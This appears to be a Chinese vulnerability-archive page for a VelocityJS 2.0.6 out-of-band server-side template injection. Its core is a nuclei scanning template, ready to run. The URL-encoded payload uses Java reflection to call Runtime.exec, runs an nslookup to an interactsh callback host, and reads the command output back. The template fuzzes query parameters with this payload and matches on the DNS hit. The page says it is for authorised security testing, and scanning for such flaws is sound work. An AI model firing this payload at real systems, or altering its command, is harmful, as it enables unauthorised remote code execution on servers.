---
title: 'velocityjs-oob: VelocityJS 2.0.6 - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: VelocityJS 2.0.6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/velocityjs-oob.yaml
biupoc_url: https://poc.biu.life/ti/1egjGWhfy9kScxStiqW7Ti17xLT5hLR3yr_QUXrlqL9_NoRvfCbqgcRqmlymTp6toNtYycUBm98dLp-Sufd83JQQA08XaQuhWhOtErS_fMQ5LW0
references:
- https://s4e.io/tools/velocityjs-out-of-band-template-injection-ssti-scanner
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
---

# velocityjs-oob: VelocityJS 2.0.6 - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1egjGWhfy9kScxStiqW7Ti17xLT5hLR3yr_QUXrlqL9_NoRvfCbqgcRqmlymTp6toNtYycUBm98dLp-Sufd83JQQA08XaQuhWhOtErS_fMQ5LW0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VelocityJS 2.0.6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: velocityjs-oob

info:
  name: VelocityJS 2.0.6 - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://www.npmjs.com/package/velocityjs
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%23set%28%24var%3D%27%27%29%23%23%0A%23set%28%24runtime%3D%24var.class.forName%28%27java.lang.Runtime%27%29%29%23%23%0A%23set%28%24character%3D%24var.class.forName%28%27java.lang.Character%27%29%29%23%23%0A%23set%28%24string%3D%24var.class.forName%28%27java.lang.String%27%29%29%23%23%0A%23set%28%24rce%3D%24runtime.getRuntime%28%29.exec%28%27nslookup%20-type%3DSRV%20{{interactsh-url}}%27%29%29%23%23%0A%24rce.waitFor%28%29%0A%23set%28%24output%3D%24rce.getInputStream%28%29%29%23%23%0A%23foreach%28%24i%20in%20%5B1..%24output.available%28%29%5D%29%24string.valueOf%28%24character.toChars%28%24output.read%28%29%29%29%23end'

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a0047304502204f6955471e5585c3b45d089e39d4a2c56782d388b3fc036370056392dfc2ce14022100d304d34c7c47d1ca29fff41a527a76abbbc1d5ed54680a26691e810bd7e82e91:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_velocityjs-oob-velocityjs-2-0-6-out-of-band-template-injection.yaml`](../../pocs/2025/2025_velocityjs-oob-velocityjs-2-0-6-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/velocityjs-oob.yaml
- https://s4e.io/tools/velocityjs-out-of-band-template-injection-ssti-scanner
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates
